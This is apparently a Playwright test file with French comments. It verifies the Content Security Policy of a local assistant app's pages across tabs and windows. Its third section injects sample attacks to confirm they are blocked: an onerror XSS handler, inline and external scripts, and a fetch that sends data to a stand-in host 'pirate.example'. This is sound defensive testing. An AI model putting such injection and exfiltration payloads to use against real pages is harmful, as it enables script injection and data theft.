import os as _os
RACINE = _os.environ.get("JARVIS_RACINE") or _os.path.abspath(_os.path.join(_os.path.dirname(_os.path.abspath(__file__)), "..", ".."))
# 10.4 (audit, point 17) : les règles des pages du PC (CSP), dans un vrai navigateur. Tout ce que HAPPY charge passe, sur
# chaque page et chaque onglet ; un code posé dans la page ne s'exécute pas et rien ne part vers un site.
import os, sys, tempfile, time
os.environ["HOME"] = os.environ["USERPROFILE"] = tempfile.mkdtemp(prefix="home_csp_")
for v in ("JARVIS_SANS_MCP", "JARVIS_SANS_TELEGRAM", "JARVIS_SANS_VECTEURS", "JARVIS_SANS_EVOLUTION", "JARVIS_SANS_MODELE"):
    os.environ[v] = "1"
sys.path.insert(0, RACINE)
from types import SimpleNamespace as NS
from playwright.sync_api import sync_playwright
from page_test import ouvrir, page_prete
import happy as j
import happy_code
import happy_serveur as S

happy_code.fil_chat[:] = [{"role": "assistant", "contenu": "### Dessin\n```mermaid\nflowchart TD\n  A --> B\n```"}]
OREILLE = """addEventListener("securitypolicyviolation", e => (window.__refus = window.__refus || []).push(e.effectiveDirective + " " + (e.blockedURI || "").slice(0, 90)));"""
serveur, url = S.lancer_serveur()
base = url.split("?")[0].rstrip("/")
base = base[:base.index("/", 8)] if "/" in base[8:] else base


def verifie(nom, vrai):
    print("  ", "ok  " if vrai else "FAUX", nom)


refus = lambda page: page.evaluate("window.__refus || []")
with sync_playwright() as pw:
    nav = ouvrir(pw)
    contexte = nav.new_context(viewport={"width": 1280, "height": 800}); contexte.add_init_script(OREILLE)
    contexte.route(lambda u: not u.startswith(base) and u.startswith("http"), lambda r: r.abort())      # aucun vrai site pendant un test
    print("=== 1) la page principale, onglet par onglet")
    page = page_prete(NS(new_page=lambda **k: contexte.new_page()), url)
    onglets = page.evaluate("[...new Set([...document.querySelectorAll('[data-page]')].map(e => e.dataset.page))]")
    for o in onglets:
        page.evaluate("o => HAPPY.aller(o)", o); time.sleep(0.4)
    verifie(f"{len(onglets)} onglets ouverts, rien de refusé : {refus(page)[:5]}", len(onglets) > 5 and not refus(page))
    page.evaluate("HAPPY.aller('chat')")
    # le fil est redessiné à chaque ouverture de l'onglet : on attend le dessin lui-même, pas l'instant où il apparaît
    dessin = "[...document.querySelectorAll('.diag-zone img')].some(i => i.naturalWidth > 20)"
    try:
        dessine = bool(page.wait_for_function(dessin, timeout=40_000))
    except Exception:
        dessine = False
    verifie("un diagramme se dessine dans son cadre isolé", dessine)
    verifie("pywebview peut encore parler à la page (eval)", page.evaluate("(0, eval)('1 + 1')") == 2)
    verifie(f"rien de refusé après le dessin : {refus(page)[:5]}", not refus(page))
    print("=== 2) les autres fenêtres")
    for nom in ("hud.html", "bulle.html", "hologramme.html", "dev.html"):
        p = contexte.new_page(); erreurs = []; p.on("pageerror", lambda e: erreurs.append(str(e)[:120]))
        p.goto(f"{base}/{nom}"); time.sleep(3)
        verifie(f"{nom} : rien de refusé {refus(p)[:5]} {erreurs[:2]}", not refus(p) and not erreurs)
        p.close()
    print("=== 3) ce qui doit être refusé")
    page.evaluate("""() => { const d = document.createElement("div"); d.innerHTML = '<img src="x" onerror="window.touche=1">'; document.body.append(d);
      const s = document.createElement("script"); s.textContent = "window.touche=2"; document.body.append(s);
      const e = document.createElement("script"); e.src = "https://pirate.example/x.js"; document.body.append(e); }"""); time.sleep(1)
    verifie("un code posé dans la page ne s'exécute pas", page.evaluate("window.touche === undefined"))
    verifie("un script d'un site est refusé", any("pirate.example" in x for x in refus(page)))
    verifie("rien ne part vers un site", page.evaluate("fetch('https://pirate.example/?vol=1').then(() => 'parti', () => 'refusé')") == "refusé" and any(x.startswith("connect-src") for x in refus(page)))
    page.evaluate("""() => { window.__refus = []; for (const u of ["https://image.api.playstation.com/a.png", "https://pirate.example/a.png"]) { const i = new Image(); i.src = u; document.body.append(i); } }"""); time.sleep(1)
    verifie(f"images : celles de Sony passent, les autres non : {refus(page)}", [x for x in refus(page) if x.startswith("img-src")] == ["img-src https://pirate.example/a.png"])
    nav.close()
serveur.shutdown()
sys.stdout.flush(); os._exit(0)
